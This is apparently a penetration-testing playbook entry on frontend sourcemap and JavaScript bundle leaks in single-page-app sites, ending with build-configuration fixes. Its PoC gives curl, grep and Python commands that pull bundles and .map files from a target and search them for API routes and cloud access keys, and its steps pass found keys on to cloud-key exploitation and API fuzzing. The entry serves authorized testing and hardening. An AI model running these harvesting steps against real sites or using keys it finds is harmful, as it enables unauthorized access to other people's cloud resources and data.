---
title: sourcemap / frontend JS leaking APIs and secrets (first entry point for SPA bundle sites)
cve: none (misconfiguration)
severity: high
cvss: 8.6
product: Frontend/backend separated sites (Vue/React/uni-app)
versions: any
ports: 80, 443
keywords: sourcemap, js, frontend, secret, api, leak, spa
entry: /static/js/*.js.map and AK/secret bundled into the bundle
verified: false
sources: compiled from public sources (misconfiguration class)
---

## Fingerprint

```
GET /static/js/app.js.map      → 200 (sourcemap not removed)
GET /assets/index-xxxx.js      → 200, size several hundred KB
```

## Preconditions

- Target is an SPA; sourcemap not disabled, secrets not externalized.

## PoC

```bash
# 1) Find bundles and maps
curl -s https://target/ | grep -oE '(src|href)="[^"]+\.(js|css)"' | head -20
for f in $(curl -s https://target/ | grep -oE '/[^"]+\.js' | sort -u | head -10); do
  code=$(curl -s -o /tmp/x.js -w '%{http_code}' "https://target$f")
  echo "$f $code $(stat -c%s /tmp/x.js)"; 
  curl -s -o /dev/null -w "  map %{http_code}\n" "https://target$f.map"
done
# Verdict: .map returns 200 = sourcemap not removed

# 2) Recover source directory from map (to find API inventory)
python3 - <<'PY'
import json,requests
m=requests.get("https://target/static/js/app.js.map").json()
print(len(m.get("sources",[])), "source files")
for s in m["sources"][:20]: print(s)
PY

# 3) Search bundle for secrets and APIs
curl -s https://target/static/js/app.js > /tmp/app.js
grep -oE '/api/[a-zA-Z0-9_/-]+' /tmp/app.js | sort -u | head -40
grep -oiE '(accessKey|secretKey|appSecret|AES_KEY|jwt|token)[^,;]{0,60}' /tmp/app.js | head -20
# Verdict: plaintext AK/SK/secret present = can directly call cloud resources or forge signatures
```

## Exploitation steps

1. First pull the bundle and map (read-only);
2. Recover the API inventory and routes from the map's `sources` (ten times faster than directory brute-forcing);
3. Search the bundle for `aliyun/oss/tencent/cos/AES/jwt secret`;
4. Take the obtained AK/SK through the `cloud-aksk-exploit` flow to verify permissions; feed the API inventory into `api-fuzz` / `idor-methodology`;
5. Evidence: 200 on the map + first few lines of sources + matched secret fragments (masked).

## Fix and mitigation

- Disable sourcemap in production builds (`productionSourceMap:false` / `build.sourcemap:false`);
- Always deliver secrets server-side / short-lived STS, keep only public keys in the bundle.

## References

- OWASP WSTG-INFO-05; frontend build security configuration.
